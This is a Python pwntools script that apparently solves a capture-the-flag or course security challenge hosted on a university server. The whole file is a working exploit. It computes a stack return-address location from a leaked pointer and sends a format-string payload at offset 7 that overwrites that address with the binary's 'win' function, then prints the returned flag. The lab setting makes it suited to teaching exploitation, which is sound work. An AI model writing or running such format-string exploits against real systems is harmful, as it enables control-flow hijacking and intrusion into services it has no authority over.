from pwn import *

def main():
    # 1. Connect to the server
    host = "mustard.stt.rnl.tecnico.ulisboa.pt"
    port = 25198
    p = remote(host, port)

    # --- SETUP ---
    # Path to your local copy of the binary (needed to get symbols like 'win' and 'puts')
    exe = './help/return_address_again/08_return'
    elf = ELF(exe)

    # --- EXPLOIT PREPARATION ---
    # 1. Get the address of the 'win' function from the binary symbols
    win_addr = elf.symbols['win']

    # 3. Address Calculation
    # We calculated this based on GDB inputs and the Server output:
    # Local GDB Leak:   0xffffc54c
    # Local GDB Target: 0xffffc5dc
    # Distance:         0x90
    # Server Leak:      0xffffdc6c
    # ----------------------------
    # Real Target = 0xffffdc6c + 0x90 = 0xffffdcfc

    real_target_addr = 0xffffdcfc

    log.info(f"Win Address: {hex(win_addr)}")
    log.info(f"Overwriting Return Address at: {hex(real_target_addr)}")

    # 4. Payload
    # Offset 7 is what you found in the very first step
    payload = fmtstr_payload(7, {real_target_addr: win_addr})

    # 4. Send the payload
    print(f"Sending payload: {payload}")
    p.sendline(payload)

    # 5. Receive and print the response (the flag)
    # recvall() grabs everything the server sends back until it closes the connection.
    output = p.recvall().decode(errors='ignore')
    print("\n--- Server Output ---")
    print(output)

if __name__ == "__main__":
    main()
